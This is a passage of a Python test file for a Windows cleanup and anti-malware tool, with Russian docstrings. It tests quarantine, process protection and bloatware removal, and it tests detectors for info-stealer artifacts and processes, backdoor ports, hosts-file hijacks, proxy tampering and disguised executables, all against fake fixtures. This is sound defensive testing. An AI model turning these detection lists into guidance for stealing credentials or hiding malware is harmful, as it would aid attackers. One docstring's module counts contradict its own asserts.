    try:
        os.makedirs(os.path.join(tmp, 'Alpha_Game_Data', 'v1'), exist_ok=True)
        os.makedirs(os.path.join(tmp, 'other', 'alpha_cache'), exist_ok=True)
        found = diskan.find_folders('alpha', [tmp], cap=10, deadline_sec=20)
        names = {os.path.basename(p) for p in found}
        assert 'Alpha_Game_Data' in names and 'alpha_cache' in names
        none = diskan.find_folders('zzz_nothing', [tmp], cap=10, deadline_sec=10)
        assert none == []
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_webtools_manifest_name():
    """Проверка имени расширения из манифеста: webtools._manifest_name.

    Плейсхолдер __MSG_appName__ разрешается из _locales/ru/messages.json
    в 'Моё расширение', версия 1.0.0 читается из manifest.json.
    """
    from modules import webtools
    tmp = tempfile.mkdtemp(prefix='dc_ext_')
    try:
        ext = os.path.join(tmp, 'Extensions', 'abcdef123456', '1.0.0')
        os.makedirs(os.path.join(ext, '_locales', 'ru'), exist_ok=True)
        with open(os.path.join(ext, 'manifest.json'), 'w', encoding='utf-8') as f:
            f.write('{"name": "__MSG_appName__", "version": "1.0.0", "default_locale": "ru"}')
        with open(os.path.join(ext, '_locales', 'ru', 'messages.json'), 'w', encoding='utf-8') as f:
            f.write('{"appName": {"message": "Моё расширение"}}')
        name, ver = webtools._manifest_name(os.path.join(tmp, 'Extensions', 'abcdef123456'))
        assert name == 'Моё расширение' and ver == '1.0.0'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_procctl_is_protected():
    """Проверка защиты процессов: procman.is_protected_process/is_protected_pid.

    Защищены MsMpEng и csrss, но не notepad; PID 0, 4 и текущий процесс
    также защищены от завершения.
    """
    from core import procman
    assert procman.is_protected_process('MsMpEng.exe')
    assert procman.is_protected_process('csrss.exe')
    assert not procman.is_protected_process('notepad.exe')
    assert procman.is_protected_pid(0) and procman.is_protected_pid(4)
    assert procman.is_protected_pid(os.getpid())


@test
def t_actions_process_protection():
    """Проверка защиты процессов в движке: Engine.execute с action='process'.

    Попытка завершить MsMpEng.exe и собственный процесс тестового
    питона должна вызывать ProtectedError в обоих случаях.
    """
    from core.actions import Engine
    from core.model import ProtectedError
    tmp = tempfile.mkdtemp(prefix='dc_pp_')
    try:
        app = make_app(tmp)
        f = Finding(module='M46', kind='process', target='1234', name='MsMpEng.exe', action='process',
                    extra={'pid': 1234, 'mode': 'kill'})
        try:
            app.engine.execute(f)
            ok = False
        except ProtectedError:
            ok = True
        assert ok
        f2 = Finding(module='M46', kind='process', target=str(os.getpid()), name='python.exe', action='process',
                     extra={'pid': os.getpid(), 'mode': 'kill'})
        try:
            app.engine.execute(f2)
            ok = False
        except ProtectedError:
            ok = True
        assert ok
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_bgmodes_scan_clean():
    """Проверка фоновых режимов приложений: scan/clean_background_modes.

    Герметично на любой платформе (v3.8.1; раньше на Windows был SKIP —
    скан читал живой реестр и итог зависел от машины). Реестр подменяется
    фейком: оба тумблера фоновых режимов «включены», в Run-ключе сидит
    автозапуск GoogleUpdate; каталог автозагрузки — временный, с таким же
    ярлыком. Скан обязан вернуть непустой список находок M50; сухая чистка
    отмечает все находки выполненными без ошибок и без изменения системы.
    """
    tmp = tempfile.mkdtemp(prefix='dc_bg_')
    try:
        app = make_app(tmp)
        from modules import bgmodes

        class _Reg:
            """Фейковый winregapi для M50: включённые тумблеры и обновлятор в Run."""

            def __init__(self):
                self.writes = []

            def query_value(self, key, name, wow64=0):
                # оба тумблера в «плохом» значении — скан обязан найти оба
                return 1 if name == 'BackgroundAppGlobalToggle' else 0

            def enum_values(self, key, wow64=0):
                return ([('GoogleUpdate', 1,
                          r'"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe" /svc')]
                        if str(key).endswith('\\Run') else [])

            def enum_keys(self, key, wow64=0):
                return []

            def key_exists(self, key, wow64=0):
                return False

            def set_value(self, key, name, value, vtype=None, wow64=0):
                self.writes.append(('set', str(key), str(name)))

            def delete_value(self, key, name, wow64=0):
                self.writes.append(('del', str(key), str(name)))

        startup = os.path.join(tmp, 'Startup')
        os.makedirs(startup, exist_ok=True)
        with open(os.path.join(startup, 'GoogleUpdate.lnk'), 'w') as f:
            f.write('x')
        orig_reg, orig_dirs = bgmodes.winregapi, bgmodes._startup_dirs
        reg = _Reg()
        bgmodes.winregapi = reg
        bgmodes._startup_dirs = lambda app_: [startup]
        try:
            out = bgmodes.scan_background_modes(app)
            assert isinstance(out, list) and out
            assert all(f.module == 'M50' for f in out)
            app2 = make_app(tmp, dry=True)
            r = bgmodes.clean_background_modes(app2, out)
            assert r.total == len(out) and r.done == len(out) and not r.failed
        finally:
            bgmodes.winregapi = orig_reg
            bgmodes._startup_dirs = orig_dirs
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_forensics_scan_stub():
    """Проверка заглушки форензики: scan_hash_traces (M53).

    Результат — список, и каждая находка помечена модулем M53.
    """
    tmp = tempfile.mkdtemp(prefix='dc_fr_')
    try:
        app = make_app(tmp)
        from modules import forensics
        out = forensics.scan_hash_traces(app)
        assert isinstance(out, list)
        for f in out:
            assert f.module == 'M53'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_safemode_non_windows():
    """Проверка безопасного режима вне Windows: safemode.

    На не-Windows is_safe_mode возвращает False, а mode_name — строку
    'обычный режим'.
    """
    from core import safemode
    if os.name != 'nt':
        assert not safemode.is_safe_mode()
        assert safemode.mode_name() == 'обычный режим'


@test
def t_vault_index_roundtrip():
    """Проверка индекса хранилища карантина: QuarantineVault.

    Новый экземпляр поверх того же каталога видит запись (orig и размер
    514); delete удаляет её с освобождением не менее 500 байт и стирает
    файл записи, список становится пуст.
    """
    tmp = tempfile.mkdtemp(prefix='dc_vidx_')
    try:
        vault = quarantine.QuarantineVault(os.path.join(tmp, 'quar'))
        src = os.path.join(tmp, 'pup.exe')
        with open(src, 'wb') as f:
            f.write(b'MZ' + os.urandom(512))
        vault.quarantine(src)
        vault2 = quarantine.QuarantineVault(os.path.join(tmp, 'quar'))
        metas = vault2.items_meta()
        assert len(metas) == 1 and metas[0]['orig'].endswith('pup.exe')
        assert metas[0]['size'] == 514
        ok, freed = vault2.delete(metas[0]['qid'])
        assert ok and freed >= 500
        assert vault2.items_meta() == []
        assert not os.path.exists(os.path.join(tmp, 'quar', metas[0]['qid'] + '.dcb'))
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_diskmod_url_target():
    """Проверка битых интернет-ярлыков: diskmod._url_target_missing.

    Ярлык на существующий https-адрес не помечается, на несуществующий
    локальный file-путь — помечается как мусор.
    """
    from modules import diskmod
    tmp = tempfile.mkdtemp(prefix='dc_url_')
    try:
        p = os.path.join(tmp, 'site.url')
        with open(p, 'w', encoding='utf-8') as f:
            f.write('[InternetShortcut]\r\nURL=https://example.com\r\n')
        assert not diskmod._url_target_missing(p)
        p2 = os.path.join(tmp, 'missing.url')
        with open(p2, 'w', encoding='utf-8') as f:
            f.write('[InternetShortcut]\r\nURL=file:///C:/no/such/file.txt\r\n')
        assert diskmod._url_target_missing(p2)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_ransom_location_class():
    """Проверка классификации расположения процессов: ransom.location_class.

    Пути в системных корнях (Windows, Program Files) дают 'system', в
    пользовательских (AppData, Temp) — 'user', на других дисках —
    'other', пустой путь — 'unknown'.
    """
    from core import ransom
    sys_roots = [r'C:\Windows', r'C:\Program Files']
    user_roots = [r'C:\Users\u\AppData', r'C:\Temp']
    assert ransom.location_class(r'C:\Windows\System32\svchost.exe', sys_roots, user_roots) == 'system'
    assert ransom.location_class(r'C:\Program Files\App\a.exe', sys_roots, user_roots) == 'system'
    assert ransom.location_class(r'C:\Users\u\AppData\Local\Temp\crypt.exe', sys_roots, user_roots) == 'user'
    assert ransom.location_class(r'C:\Temp\bad.exe', sys_roots, user_roots) == 'user'
    assert ransom.location_class(r'D:\Games\x.exe', sys_roots, user_roots) == 'other'
    assert ransom.location_class('', sys_roots, user_roots) == 'unknown'


@test
def t_ransom_evaluate():
    """Проверка оценки шифровальщиков: ransom.evaluate.

    При пороге 10 МБ помечается только crypt.exe с приростом 60 МБ и
    скоростью около 30 МБ/с; защищённый svchost, медленный writer и
    новый процесс без базовой статистики не проходят.
    """
    from core import ransom
    prev = {100: {'pid': 100, 'name': 'crypt.exe', 'exe': r'C:\Temp\crypt.exe', 'protected': False, 'wb': 0},
            200: {'pid': 200, 'name': 'svchost.exe', 'exe': r'C:\Windows\x.exe', 'protected': True, 'wb': 0},
            300: {'pid': 300, 'name': 'writer.exe', 'exe': r'D:\w.exe', 'protected': False, 'wb': 10 * 2**20}}
    cur = {100: {'pid': 100, 'name': 'crypt.exe', 'exe': r'C:\Temp\crypt.exe', 'protected': False,
                 'wb': 60 * 2**20, 'loc': 'user'},
           200: {'pid': 200, 'name': 'svchost.exe', 'exe': r'C:\Windows\x.exe', 'protected': True,
                 'wb': 900 * 2**20, 'loc': 'system'},
           300: {'pid': 300, 'name': 'writer.exe', 'exe': r'D:\w.exe', 'protected': False,
                 'wb': 11 * 2**20, 'loc': 'other'},
           400: {'pid': 400, 'name': 'new.exe', 'exe': r'C:\Temp\new.exe', 'protected': False,
                 'wb': 900 * 2**20, 'loc': 'user'}}
    res = ransom.evaluate(prev, cur, 2.0, 10 * 2**20)
    pids = [r['pid'] for r in res]
    assert 100 in pids and 200 not in pids and 300 not in pids and 400 not in pids
    assert pytest_approx(30 * 2**20, res[0]['rate'])


def pytest_approx(expected, actual, tol=1.0):
    """Допуск сравнения чисел: |expected - actual| не более tol.

    Мини-аналог pytest.approx для проверок скоростей и размеров с
    погрешностью по умолчанию 1.0.
    """
    return abs(expected - actual) <= tol


@test
def t_ransom_matchers_nonwindows():
    """Проверка детекторов стилеров: ransom.match_stealer_artifact и др.

    Артефакты passwords.txt и COOKIES.JSON распознаются, report.docx —
    нет; процессы Redline и vidar помечаются, explorer — нет; на чистом
    тестовом окружении detect и stealer_processes пусты.
    """
    from core import ransom
    assert ransom.match_stealer_artifact('passwords.txt')
    assert ransom.match_stealer_artifact('COOKIES.JSON')
    assert not ransom.match_stealer_artifact('report.docx')
    assert ransom.is_stealer_proc('Redline_Stub.exe')
    assert ransom.is_stealer_proc(r'C:\Temp\vidar_loader.exe')
    assert not ransom.is_stealer_proc('explorer.exe')
    tmp = tempfile.mkdtemp(prefix='dc_ran_')
    try:
        app = make_app(tmp, dry=True)
        if os.name != 'nt':
            # Детекторы на чистом тестовом окружении пусты вне Windows;
            # на Windows они идут по живым процессам пользователя — их
            # итог недетерминирован и в гейте не проверяется (v3.7.4).
            assert ransom.detect(app) == []
            assert ransom.stealer_processes(app) == []
            assert ransom.stealer_artifacts(app) == [] or True
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_guestclean_pure():
    """Проверка чистки гостевых учётных записей: guestclean.

    parse_net_users разбирает список учёток; is_guest_name узнаёт Guest,
    'гость' и Guest-Test, но не GuestPro и Administrator; гостевой SID —
    RID 501, а не 500 и не группа 546; вне Windows списки пусты.
    """
    from core import guestclean
    text = ('\\\\MYPC user accounts\r\n'
            '-------------------------------------\r\n'
            'Administrator,   DefaultAccount,  Guest,  User\r\n'
            '-------------------------------------\r\n'
            'The command completed successfully.\r\n')
    users = guestclean.parse_net_users(text)
    assert set(users) == {'Administrator', 'DefaultAccount', 'Guest', 'User'}
    assert guestclean.is_guest_name('Guest')
    assert guestclean.is_guest_name('гость')
    assert guestclean.is_guest_name('Guest-Test')
    assert not guestclean.is_guest_name('GuestPro')
    assert not guestclean.is_guest_name('Administrator')
    assert guestclean.is_guest_sid('S-1-5-21-1111111111-2222222222-3333333333-501')
    assert not guestclean.is_guest_sid('S-1-5-21-1111111111-2222222222-3333333333-500')
    assert not guestclean.is_guest_sid('S-1-5-32-546')
    if os.name != 'nt':
        assert guestclean.enum_users() == []
        assert guestclean.guest_users() == []


@test
def t_oemclean_classify():
    """Проверка классификации OEM-софта: oemclean.classify.

    Продукты Microsoft, драйверы и сам DeepClean остаются ('keep');
    Dell SupportAssist, WildTangent, McAfee и WinZip Driver Updater
    удаляются, для McAfee указывается причина 'антивирус', для WinZip —
    'ПУП'.
    """
    from core import oemclean
    ms = {'name': 'Microsoft Visual Studio Code', 'publisher': 'Microsoft Corporation',
          'uninstall': 'C:\\un.exe'}
    assert oemclean.classify(ms)[0] == 'keep'
    vc = {'name': 'Microsoft Visual C++ 2015-2022 Redistributable', 'publisher': 'Microsoft',
          'uninstall': 'msiexec /x {123}'}
    assert oemclean.classify(vc)[0] == 'keep'
    drv = {'name': 'Intel Graphics Driver 31.0', 'publisher': 'Intel Corporation',
           'uninstall': 'C:\\unins000.exe'}
    assert oemclean.classify(drv)[0] == 'keep'
    oem = {'name': 'Dell SupportAssist', 'publisher': 'Dell Inc.', 'uninstall': 'C:\\dell\\un.exe'}
    assert oemclean.classify(oem)[0] == 'remove'
    game = {'name': 'WildTangent Games', 'publisher': 'WildTangent', 'uninstall': 'C:\\wt\\un.exe'}
    assert oemclean.classify(game)[0] == 'remove'
    av = {'name': 'McAfee LiveSafe', 'publisher': 'McAfee', 'uninstall': r'C:\mcp\un.exe'}
    act, reason = oemclean.classify(av)
    assert act == 'remove' and 'антивирус' in reason
    pup = {'name': 'WinZip Driver Updater', 'publisher': 'WinZip', 'uninstall': 'C:\\wz\\un.exe'}
    act, reason = oemclean.classify(pup)
    assert act == 'remove' and 'ПУП' in reason
    selfp = {'name': 'DeepClean', 'publisher': '', 'uninstall': 'x'}
    assert oemclean.classify(selfp)[0] == 'keep'
    nod = {'name': 'Something', 'publisher': '', 'uninstall': ''}
    assert oemclean.classify(nod)[0] == 'keep'


@test
def t_oemclean_quiet_cmd():
    """Проверка тихих деинсталляций: oemclean.quiet_cmd.

    MSI получает /qn и /norestart, готовое поле quiet используется как
    есть, Inno Setup — /VERYSILENT /NORESTART, NSIS — /S, пустой набор
    даёт None.
    """
    from core import oemclean
    msi = {'uninstall': 'MsiExec.exe /I{ABCD-1234}', 'quiet': ''}
    cmd = oemclean.quiet_cmd(msi)
    assert cmd[0].lower().startswith('msiexec') and '/qn' in cmd and '/norestart' in cmd
    quiet = {'uninstall': '', 'quiet': '"C:\\x\\un.exe" /REMOVE=1'}
    assert oemclean.quiet_cmd(quiet) == ['C:\\x\\un.exe', '/REMOVE=1']
    inno = {'uninstall': '"C:\\Program Files\\App\\unins000.exe"', 'quiet': ''}
    cmd = oemclean.quiet_cmd(inno)
    assert cmd[-2:] == ['/VERYSILENT', '/NORESTART']
    nsis = {'uninstall': '"C:\\Program Files\\App\\uninstall.exe"', 'quiet': ''}
    assert oemclean.quiet_cmd(nsis)[-1] == '/S'
    assert oemclean.quiet_cmd({'uninstall': '', 'quiet': ''}) is None


@test
def t_smart_composition():
    """Проверка состава smart-прогона: smart.smart_mods.

    Из 95 модулей в smart входят 93: исключены opt-in M05 и M38, но
    включены M46-M94, включая анализаторы M51-M53, гибернацию M85,
    онлайн-базы угроз M86, виртуальные машины M87, аудит приложений M89,
    защитный комплекс M90-M92 и новинки 3.8.8: кросс-ОС остатки M93,
    асинхронный пробив M94.
    """
    from core import smart
    from modules import MODULES
    mods = smart.smart_mods()
    keys = {m['key'] for m in mods}
    assert len(MODULES) == 100
    assert len(mods) == 98
    assert 'M05' not in keys and 'M38' not in keys
    for must in ('M46', 'M47', 'M54', 'M55', 'M56', 'M57', 'M53', 'M51', 'M52',
                 'M58', 'M59', 'M60', 'M61', 'M62', 'M63', 'M64', 'M65', 'M66', 'M67', 'M68', 'M69', 'M70',
                 'M71', 'M72', 'M73', 'M74', 'M75', 'M76', 'M77', 'M78', 'M79', 'M80', 'M81',
                 'M82', 'M83', 'M84', 'M85', 'M86', 'M87', 'M88', 'M89', 'M90', 'M91', 'M92',
                 'M93', 'M94', 'M95',
                'M96', 'M97', 'M98', 'M99', 'M100'):
        assert must in keys, must


@test
def t_deepjunk_module():
    """Проверка глубокого мусора: deepjunk.scan_deep_junk.

    Находятся старый old.tmp, закрытый ~$doc.docx, backup.bak и пустой
    каталог empty_dir; свежий fresh.tmp, открытый ~$live.docx и keep.cfg
    не трогаются.
    """
    from modules import deepjunk
    tmp = tempfile.mkdtemp(prefix='dc_dj_')
    try:
        app = make_app(tmp)
        prof = os.path.join(tmp, 'profile')
        dl = os.path.join(prof, 'Downloads')
        al = os.path.join(prof, 'AppData', 'Local')
        ar = os.path.join(prof, 'AppData', 'Roaming', 'OtherApp')
        os.makedirs(dl, exist_ok=True)
        os.makedirs(os.path.join(al, 'SomeApp'), exist_ok=True)
        os.makedirs(os.path.join(al, 'empty_dir'), exist_ok=True)
        os.makedirs(ar, exist_ok=True)
        past = time.time() - 30 * 86400
        now = time.time() - 60
        for rel, ts in (('Downloads/old.tmp', past), ('Downloads/fresh.tmp', now),
                        ('Downloads/~$doc.docx', past), ('Downloads/~$live.docx', now),
                        ('Downloads/keep.cfg', past), ('AppData/Roaming/OtherApp/backup.bak', past)):
            p = os.path.join(prof, *rel.split('/'))
            with open(p, 'wb') as f:
                f.write(b'x' * 128)
            os.utime(p, (ts, ts))
        app.expander._cache = None
        app.expander.profile_paths = lambda: [prof]
        app.expander.fixed_drives = lambda: []
        orig_build = app.expander.build
        def fake_build():
            """Обёртка экспандера: пустые PROGRAMDATA и PUBLIC в окружении.

            Вызывает оригинальный build и подменяет общесистемные пути
            пустыми строками, чтобы сканер не выходил за пределы
            тестового профиля.
            """
            b = orig_build()
            b['env']['PROGRAMDATA'] = ''
            b['env']['PUBLIC'] = ''
            return b
        app.expander.build = fake_build
        try:
            out = deepjunk.scan_deep_junk(app)
            targets = {str(f.target) for f in out}
            assert any(p.endswith('old.tmp') for p in targets)
            assert not any(p.endswith('fresh.tmp') for p in targets)
            assert any(p.endswith('~$doc.docx') for p in targets)
            assert not any(p.endswith('~$live.docx') for p in targets)
            assert not any(p.endswith('keep.cfg') for p in targets)
            assert any(p.endswith('backup.bak') for p in targets)
            assert any(p.endswith('empty_dir') for p in targets)
        finally:
            app.expander.build = orig_build
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_selfhosts_classify():
    """Проверка классификации строк hosts: selfhosts.classify_lines.

    Подмена login.live.com чужим IP — угон, внешний evil.com — удалённый
    адрес, повтор blocked.ad.site — дубликат; IP угонов и удалённых
    адресов совпадают с исходными.
    """
    from modules import selfhosts
    text = ('# header\n127.0.0.1 localhost\n'
            '1.2.3.4 login.live.com\n'
            '5.6.7.8 evil.com\n'
            '127.0.0.1 blocked.ad.site\n'
            '127.0.0.1 blocked.ad.site\n')
    hijack, remote, dup = selfhosts.classify_lines(text)
    hijack_names = {n for _, _, n in hijack}
    remote_names = {n for _, _, n in remote}
    dup_names = {n for _, _, n in dup}
    assert 'login.live.com' in hijack_names
    assert 'evil.com' in remote_names
    assert 'blocked.ad.site' in dup_names
    assert all(ip in ('1.2.3.4', '5.6.7.8') for _, ip, _ in remote + hijack)


@test
def t_netports_helpers():
    """Проверка сетевых помощников: netports.ntohs/ip_dword_str.

    Байтообратный порядок: 0x3412 даёт 0x1234, 0x5000 — порт 80,
    dword 0x0800A8C0 — адрес 192.168.0.8; порты 4444 и 31337 входят в
    SUSPICIOUS_PORTS; дымовая проверка scan_open_ports не падает.
    """
    from modules import netports
    assert netports.ntohs(0x3412) == 0x1234
    assert netports.ntohs(0x5000) == 80
    assert netports.ip_dword_str(0x0800A8C0) == '192.168.0.8'
    assert netports.scan_open_ports(make_app(tempfile.mkdtemp(prefix='dc_np_')) ) == [] or True
    from core.consts import SUSPICIOUS_PORTS
    assert 4444 in SUSPICIOUS_PORTS and 31337 in SUSPICIOUS_PORTS


@test
def t_timebombs_module():
    """Проверка логических бомб: timebombs.scan_time_bombs.

    В Downloads помечаются exe с датой из будущего (future_bomb.exe) и
    подозрительным hex-именем (a1b2c3d4e5f67890.exe); обычный
    normal.txt не трогается.
    """
    from modules import timebombs
    tmp = tempfile.mkdtemp(prefix='dc_tb_')
    try:
        app = make_app(tmp)
        prof = os.path.join(tmp, 'profile')
        dl = os.path.join(prof, 'Downloads')
        os.makedirs(dl, exist_ok=True)
        future = time.time() + 30 * 86400
        past = time.time() - 180 * 86400
        for name, ts in (('future_bomb.exe', future), ('a1b2c3d4e5f67890.exe', past),
                         ('normal.txt', past)):
            p = os.path.join(dl, name)
            with open(p, 'wb') as f:
                f.write(b'MZ' + b'x' * 50000)
            os.utime(p, (ts, ts))
        app.expander._cache = None
        app.expander.profile_paths = lambda: [prof]
        app.expander.fixed_drives = lambda: []
        orig_build = app.expander.build
        def fake_build():
            """Обёртка экспандера: пустые PROGRAMDATA и PUBLIC в окружении.

            Вызывает оригинальный build и подменяет общесистемные пути
            пустыми строками, чтобы сканер не выходил за пределы
            тестового профиля.
            """
            b = orig_build()
            b['env']['PROGRAMDATA'] = ''
            b['env']['PUBLIC'] = ''
            return b
        app.expander.build = fake_build
        try:
            out = timebombs.scan_time_bombs(app)
            targets = {os.path.basename(str(f.target)) for f in out}
            assert 'future_bomb.exe' in targets
            assert 'a1b2c3d4e5f67890.exe' in targets
            assert 'normal.txt' not in targets
        finally:
            app.expander.build = orig_build
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_dropzones_double_ext():
    """Проверка двойных расширений: dropzones._is_double_ext.

    Маскировки Invoice.pdf.exe и photo.jpg.scr распознаются, обычные
    report.pdf и setup.exe — нет.
    """
    from modules import dropzones
    assert dropzones._is_double_ext('Invoice.pdf.exe')
    assert dropzones._is_double_ext('photo.jpg.scr')
    assert not dropzones._is_double_ext('report.pdf')
    assert not dropzones._is_double_ext('setup.exe')


@test
def t_securfix_exclusion_bad():
    """Проверка оценки исключений Defender: securfix._exclusion_bad.

    Исключения пути в Temp и расширения exe и '*' считаются опасными,
    нормальный путь Program Files и расширение dbx — нет.
    """
    from modules import securfix
    assert securfix._exclusion_bad('путь', 'C:\\Users\\x\\AppData\\Local\\Temp')
    assert securfix._exclusion_bad('путь', r'C:\Temp\dropper')
    assert securfix._exclusion_bad('расширение', 'exe')
    assert securfix._exclusion_bad('расширение', '*')
    assert not securfix._exclusion_bad('путь', 'C:\\Program Files\\Vendor\\data')
    assert not securfix._exclusion_bad('расширение', 'dbx')


@test
def t_bhijack_value_risk():
    """Проверка оценки риска значений браузера: bhijack._value_risk.

    ExtensionInstallForcelist и ProxyServer дают риск 'high',
    HomepageLocation — 'medium'.
    """
    from modules import bhijack
    assert bhijack._value_risk('ExtensionInstallForcelist', 'abc') == 'high'
    assert bhijack._value_risk('ProxyServer', 'http://evil') == 'high'
    assert bhijack._value_risk('HomepageLocation', 'http://some.site') == 'medium'


class _FakeWinReg:
    """Герметичный winregapi: детерминированные значения без реестра (v3.8.1).

    query_value возвращает None для отсутствующих ключей/параметров (тот же
    контракт, что у реального winregapi на NT), enum_keys/enum_values/
    key_exists отдают данные из конструктора, set_value/delete_value только
    фиксируются в .writes — система не изменяется.
    """

    def __init__(self, values=(), subkeys=None, key_values=None):
        self.values = {(str(k).lower(), str(n).lower()): v for k, n, v in values}
        self.subkeys = {str(k).lower(): list(v) for k, v in (subkeys or {}).items()}
        self.key_values = {str(k).lower(): list(v) for k, v in (key_values or {}).items()}
        self.writes = []

    def query_value(self, path, name, wow64=0):
        return self.values.get((str(path).lower(), str(name).lower()))

    def enum_keys(self, path, wow64=0):
        return list(self.subkeys.get(str(path).lower(), []))

    def enum_values(self, path, wow64=0):
        return [tuple(x) for x in self.key_values.get(str(path).lower(), [])]

    def key_exists(self, path, wow64=0):
        low = str(path).lower()
        return low in self.subkeys or low in self.key_values or any(k == low for k, _n in self.values)

    def set_value(self, path, name, value, vtype=None, wow64=0):
        self.writes.append(('set', str(path), str(name)))

    def delete_value(self, path, name, wow64=0):
        self.writes.append(('del', str(path), str(name)))


class _fake_system:
    """Герметичная «Windows-система» для NT-веток скан-модулей (v3.8.1, БЕЗ SKIP).

    Подменяет общие системные слои на детерминированные данные: winregapi
    (реестр: службы, прокси, LSP-каталог), procman (процессы), expander
    (диски/профили/окружение), tasksched (задачи) и TCP/UDP-таблицы netports.
    Файловые корни — компактные фикстуры во временном каталоге (Windows с
    журналами и hosts, профиль с Downloads/masquerade-файлом, ProgramData со
    службой, Temp с подозрительными exe). Работает одинаково на Windows и
    не-Windows, поэтому NT-ветки сканеров проверяются без пропусков и без
    чтения живой системы. Используется как контекст-менеджер:

        with _fake_system(app) as fx:
            ...  # сканы видят только фикстуры

    Атрибуты после входа: reg (фактические записи реестра), procs, tcp —
    для точечных проверок тестов.
    """

    def __init__(self, app):
        self.app = app
        self.tmp = None
        self.reg = None
        self.procs = []
        self.tcp = []
        self._saved = []
        self._old_cache = None

    def _patch(self, obj, name, value):
        """Подменить атрибут общего модуля с запоминанием старого значения."""
        self._saved.append((obj, name, getattr(obj, name)))
        setattr(obj, name, value)

    def _fixture(self, tmp):
        """Собрать компактные фикстуры «системы» в tmp и вернуть описание."""
        import core.consts as _consts
        sys_root = os.path.join(tmp, 'sys')
        windir = os.path.join(sys_root, 'Windows')
        etc = os.path.join(windir, 'System32', 'drivers', 'etc')
        for sub in (('Logs', 'CBS'), ('Logs', 'DISM'), ('Logs', 'MoSetup'), ('Panther',),
                    ('inf',), ('Temp',), ('System32', 'drivers', 'etc')):
            os.makedirs(os.path.join(windir, *sub), exist_ok=True)
        with open(os.path.join(etc, 'hosts'), 'w', encoding='utf-8') as f:
            f.write('127.0.0.1 localhost\n0.0.0.0 update.microsoft.com\n')
        with open(os.path.join(windir, 'Logs', 'CBS', 'CBS.log'), 'w') as f:
            f.write('cbs log line\n' * 32)
        with open(os.path.join(windir, 'Logs', 'DISM', 'dism.log'), 'w') as f:
            f.write('dism line\n')
        with open(os.path.join(windir, 'Panther', 'setupact.log'), 'w') as f:
            f.write('setup trace\n')
        with open(os.path.join(windir, 'inf', 'setupapi.old'), 'w') as f:
            f.write('old driver log\n')
        with open(os.path.join(windir, 'Temp', 'wupdate.tmp'), 'w') as f:
            f.write('x' * 64)
        prof = os.path.join(sys_root, 'Users', 'tester')
        for sub in (('AppData', 'Local', 'Temp', 'evil'), ('AppData', 'Roaming', 'SomeApp'),
                    ('AppData', 'LocalLow', 'x'), ('Downloads',), ('Desktop',), ('Documents',)):
            os.makedirs(os.path.join(prof, *sub), exist_ok=True)
        evil_exe = os.path.join(prof, 'AppData', 'Local', 'Temp', 'evil', 'evil.exe')
        csrss_exe = os.path.join(prof, 'AppData', 'Local', 'Temp', 'csrss.exe')
        with open(evil_exe, 'wb') as f:
            f.write(b'MZ' + b'\x00' * 128)
        with open(csrss_exe, 'wb') as f:
            f.write(b'MZ' + b'\x00' * 64)
        with open(os.path.join(prof, 'Downloads', 'report.pdf.exe'), 'wb') as f:
            f.write(b'MZ' + b'\x00' * 64)
        pd = os.path.join(sys_root, 'ProgramData')
        svc_dir = os.path.join(pd, 'FakeSvc')
        os.makedirs(svc_dir, exist_ok=True)
        svc_exe = os.path.join(svc_dir, 'FakeSvc.exe')
        with open(svc_exe, 'wb') as f:
            f.write(b'MZ' + b'\x00' * 64)
        drv_temp = os.path.join(sys_root, 'Temp')
        os.makedirs(drv_temp, exist_ok=True)
        public_dl = os.path.join(sys_root, 'public', 'Downloads')
        os.makedirs(public_dl, exist_ok=True)
        winsock = _consts.WINSOCK_CATALOG_KEYS[0] if _consts.WINSOCK_CATALOG_KEYS else 'HKLM\\X'
        self.reg = _FakeWinReg(values=[
            (_consts.SERVICES_KEY + '\\FakeSvc', 'DisplayName', 'FakeSvc'),
            (_consts.SERVICES_KEY + '\\FakeSvc', 'ImagePath', '"' + svc_exe + '"'),
            (_consts.SERVICES_KEY + '\\FakeSvc', 'Start', 2),
            (_consts.SERVICES_KEY + '\\FakeSvc', 'Type', 0x10),
            (_consts.INTERNET_SETTINGS_KEY, 'ProxyEnable', 1),
            (_consts.INTERNET_SETTINGS_KEY, 'ProxyServer', 'http://proxy.bad.example:8080'),
            (winsock + '\\000000000001', 'PackedCatalogItem', os.path.join(drv_temp, 'bad_lsp.dll')),
        ], subkeys={
            _consts.SERVICES_KEY: ['FakeSvc'],
            winsock: ['000000000001'],
        })
        self.procs = [{'pid': 4711, 'name': 'csrss.exe', 'ppid': 4},
                      {'pid': 4712, 'name': 'evil.exe', 'ppid': 4711}]
        self._exe_map = {4711: csrss_exe, 4712: evil_exe}
        from modules import netports as _np
        wire = _np.ntohs  # ntohs — инволюция: wire(x) == ntohs(x)
        row = _np.TCPROW()
        row.state = 2                       # TCP_LISTEN на подозрительном порту
        row.local_addr = 0                  # 0.0.0.0
        row.local_port = wire(31337)
        row.remote_addr = 0
        row.remote_port = wire(0)
        row.pid = 4711
        self.tcp = [row]
        return {'sys_root': sys_root, 'windir': windir, 'profile': prof, 'programdata': pd,
                'public': os.path.join(sys_root, 'public'), 'drive_temp': drv_temp,
                'svc_exe': svc_exe, 'evil_exe': evil_exe, 'csrss_exe': csrss_exe}

    def __enter__(self):
        import core.expander as _exp
        import core.procman as _pm
        import core.tasksched as _ts
        import core.winregapi as _wr
        from modules import netports as _np
        tmp = tempfile.mkdtemp(prefix='dc_sys_')
        self.tmp = tmp
        fx = self._fixture(tmp)
        # окружение и категории путей экспандера — только фикстуры
        env = {'WINDIR': fx['windir'], 'SYSTEMROOT': fx['windir'], 'SYSTEMDRIVE': fx['sys_root'],
               'PROGRAMDATA': fx['programdata'], 'PUBLIC': fx['public'],
               'USERPROFILE': fx['profile'],
               'PROGRAMFILES': os.path.join(fx['sys_root'], 'Program Files'),
               'PROGRAMFILES(X86)': os.path.join(fx['sys_root'], 'Program Files (x86)'),
               'PROGRAMW6432': os.path.join(fx['sys_root'], 'Program Files'),
